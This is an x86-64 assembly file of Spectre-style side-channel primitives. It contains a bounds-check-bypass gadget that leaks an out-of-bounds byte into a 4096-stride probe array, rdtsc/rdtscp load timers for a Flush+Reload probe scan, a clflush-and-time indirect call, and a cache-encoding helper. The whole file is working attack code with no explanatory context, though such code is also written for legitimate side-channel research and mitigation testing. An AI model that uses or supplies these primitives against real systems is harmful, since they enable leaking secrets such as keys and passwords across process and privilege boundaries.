BITS 64

global branch_predictor
global memory_access
global memory_access_lf
global indirect_call
global touch_and_break

section .text

branch_predictor:
  cmp rdi, [rdx]
  jae .skip_access

  movzx rax, byte [rsi + rdi]
  shl rax, 0Ch
  mov al, byte [rcx + rax]

.skip_access:
  ret

memory_access:
  mov r9, rdi

  rdtscp
  shl rdx, 20h
  or rax, rdx
  mov r8, rax

  mov rax, [r9]

  rdtscp
  shl rdx, 20h
  or rax, rdx

  sub rax,r8
  ret

; fast timing for the probe scan: lfence+rdtsc pairs. The rdtscp-serialized
; memory_access costs ~250 cycles/line and dominates the trial budget.
memory_access_lf:
  mov r9, rdi

  lfence
  rdtsc
  shl rdx, 20h
  or rax, rdx
  mov r8, rax

  mov rax, [r9]

  rdtscp
  lfence
  shl rdx, 20h
  or rax, rdx

  sub rax,r8
  ret

indirect_call:
  mov r9, rdi
  mov rdi, rsi
  mov rsi, rdx
  clflush [r9]

  rdtscp
  shl rdx, 20h
  or rax, rdx
  mov r8, rax

  call [r9]

  rdtscp
  shl rdx, 20h
  or rax, rdx

  sub rax,r8
  ret


touch_and_break:
  movzx eax, byte [rdi]
  shl rax, 0Ch
  mov al, byte [rax+rsi]
  ret
